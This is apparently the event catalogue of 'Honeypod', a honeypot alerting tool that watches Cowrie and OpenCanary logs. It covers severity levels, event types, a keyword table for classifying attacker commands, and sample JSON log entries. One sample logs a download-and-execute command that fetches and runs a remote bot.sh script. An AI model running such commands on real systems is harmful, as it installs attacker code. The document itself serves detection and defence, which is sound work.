# Event Catalogue

Honeypod watches two log sources — **Cowrie** (SSH/Telnet) and **OpenCanary** (multi-protocol). Only events listed here trigger an alert email; all other log lines are silently ignored.

---

## Severity Levels

| Level | Value | Color | Meaning |
|---|---|---|---|
| LOW | 1 | Blue `#2196F3` | Reconnaissance or benign probe — no credentials attempted |
| MEDIUM | 2 | Orange `#FF9800` | Credential attack or brute-force in progress |
| HIGH | 3 | Red `#D32F2F` / Purple `#7B1FA2` | Successful compromise, file transfer, or command execution |

---

## Cowrie Events

Cowrie emits structured JSON to `cowrie.json`. Each line has an `eventid` field that identifies the event type.

| `eventid` | Label | Severity | Description |
|---|---|---|---|
| `cowrie.session.connect` | New Connection | LOW | A TCP session was opened to the SSH or Telnet port |
| `cowrie.login.failed` | Brute-Force Login Attempt | MEDIUM | An attacker submitted credentials that were rejected |
| `cowrie.login.success` | SUCCESSFUL LOGIN | HIGH | An attacker successfully authenticated (Cowrie always accepts after a few failures by default) |
| `cowrie.command.input` | Command Executed | MEDIUM/HIGH | Attacker ran a command in the fake shell |
| `cowrie.session.file_download` | Malware / File Download | HIGH | Attacker downloaded a file from an external URL |
| `cowrie.session.file_upload` | File Upload Attempt | HIGH | Attacker uploaded a file to the honeypot |

### Attack classification for `cowrie.command.input`

The alerter inspects the command string to further classify the attack:

| Keywords in command | Classification |
|---|---|
| `wget`, `curl`, `tftp`, `ftp` | Malware Delivery (download command) |
| `chmod`, `./`, `bash`, `sh ` | Post-Exploitation (execution attempt) |
| `cat /etc/passwd`, `whoami`, `id `, `uname` | Enumeration / Reconnaissance |
| _(anything else)_ | Interactive Command Execution |

### Example Cowrie JSON payloads

**`cowrie.session.connect`**
```json
{
  "eventid": "cowrie.session.connect",
  "timestamp": "2024-01-15T14:23:01.123456Z",
  "session": "a1b2c3d4",
  "src_ip": "203.0.113.42",
  "src_port": 54321,
  "dst_port": 22,
  "protocol": "ssh"
}
```

**`cowrie.login.failed`**
```json
{
  "eventid": "cowrie.login.failed",
  "timestamp": "2024-01-15T14:23:05.654321Z",
  "session": "a1b2c3d4",
  "src_ip": "203.0.113.42",
  "username": "root",
  "password": "P@ssw0rd123",
  "dst_port": 22,
  "protocol": "ssh"
}
```

**`cowrie.login.success`**
```json
{
  "eventid": "cowrie.login.success",
  "timestamp": "2024-01-15T14:23:10.000000Z",
  "session": "a1b2c3d4",
  "src_ip": "203.0.113.42",
  "username": "admin",
  "password": "admin",
  "dst_port": 22,
  "protocol": "ssh"
}
```

**`cowrie.command.input`**
```json
{
  "eventid": "cowrie.command.input",
  "timestamp": "2024-01-15T14:23:15.000000Z",
  "session": "a1b2c3d4",
  "src_ip": "203.0.113.42",
  "input": "wget http://203.0.113.99/bot.sh -O /tmp/bot.sh && chmod +x /tmp/bot.sh && /tmp/bot.sh",
  "dst_port": 22
}
```

**`cowrie.session.file_download`**
```json
{
  "eventid": "cowrie.session.file_download",
  "timestamp": "2024-01-15T14:23:20.000000Z",
  "session": "a1b2c3d4",
  "src_ip": "203.0.113.42",
  "url": "http://203.0.113.99/malware.elf",
  "outfile": "/tmp/malware.elf",
  "shasum": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
  "dst_port": 22
}
```

---

## OpenCanary Events

OpenCanary emits structured JSON to `opencanary.log`. Each line has a `logtype` integer field.

| `logtype` | Label | Severity | Service | Description |
|---|---|---|---|---|
| `1000` | SSH Login Attempt | MEDIUM | SSH (port 22) | Credential attempt on the OpenCanary SSH emulator |
| `2000` | FTP Login Attempt | MEDIUM | FTP (port 21) | Credential attempt on the FTP emulator |
| `3000` | HTTP Request | LOW | HTTP (port 80/8080) | Any HTTP request to the web honeypot |
| `3001` | HTTP Login Attempt | MEDIUM | HTTP (port 80/8080) | Form submission on the fake web login page |
| `4000` | MySQL Login Attempt | MEDIUM | MySQL (port 3306) | Credential attempt on the MySQL emulator |
| `5000` | MSSQL Login Attempt | MEDIUM | MSSQL (port 1433) | Credential attempt on the MSSQL emulator |
| `6001` | Telnet Login Attempt | MEDIUM | Telnet (port 23) | Credential attempt on the Telnet emulator |
| `7001` | HTTP Proxy Request | LOW | HTTP proxy (port 8080) | Request routed through the fake HTTP proxy |
| `8001` | RDP Login Attempt | MEDIUM | RDP (port 3389) | Credential attempt on the RDP emulator |
| `9001` | VNC Login Attempt | MEDIUM | VNC (port 5900) | Credential attempt on the VNC emulator |
| `1300` | Port Scan Detected | HIGH | N/A | OpenCanary detected an nmap-style port scan across multiple ports |

### Example OpenCanary JSON payloads

**`logtype: 3000` — HTTP Request**
```json
{
  "dst_host": "10.0.0.5",
  "dst_port": 80,
  "local_time": "2024-01-15 14:30:00.123456",
  "logdata": {
    "HEADERS": {"User-Agent": "Mozilla/5.0", "Host": "10.0.0.5"},
    "METHOD": "GET",
    "PATH": "/admin",
    "RESPONSE": 200
  },
  "logtype": 3000,
  "src_host": "203.0.113.42",
  "src_port": 55678,
  "utc_time": "2024-01-15 14:30:00.123456"
}
```

**`logtype: 2000` — FTP Login Attempt**
```json
{
  "dst_host": "10.0.0.5",
  "dst_port": 21,
  "local_time": "2024-01-15 14:31:00.000000",
  "logdata": {
    "PASSWORD": "anonymous",
    "USERNAME": "anonymous"
  },
  "logtype": 2000,
  "src_host": "203.0.113.42",
  "src_port": 55679,
  "utc_time": "2024-01-15 14:31:00.000000"
}
```

**`logtype: 1300` — Port Scan**
```json
{
  "dst_host": "10.0.0.5",
  "dst_port": 0,
  "local_time": "2024-01-15 14:32:00.000000",
  "logdata": {
    "NMAPOS": "Linux",
    "NMAPTYPE": "TCP SYN",
    "NMAP_OS_ACCURACY": "98",
    "PORTS": "21,22,23,80,443,1433,3306,3389,5900,8080"
  },
  "logtype": 1300,
  "src_host": "203.0.113.42",
  "src_port": 0,
  "utc_time": "2024-01-15 14:32:00.000000"
}
```

---

## Port-to-Service Mapping

The alerter maps destination port numbers to human-readable service names for use in alert emails.

| Port | Service |
|---|---|
| 21 | FTP |
| 22 | SSH |
| 23 | Telnet |
| 25 | SMTP |
| 80 | HTTP |
| 443 | HTTPS |
| 445 | SMB |
| 1433 | MSSQL |
| 3306 | MySQL |
| 3389 | RDP |
| 5432 | PostgreSQL |
| 5900 | VNC |
| 8080 | HTTP Alt |
| 8443 | HTTPS Alt |
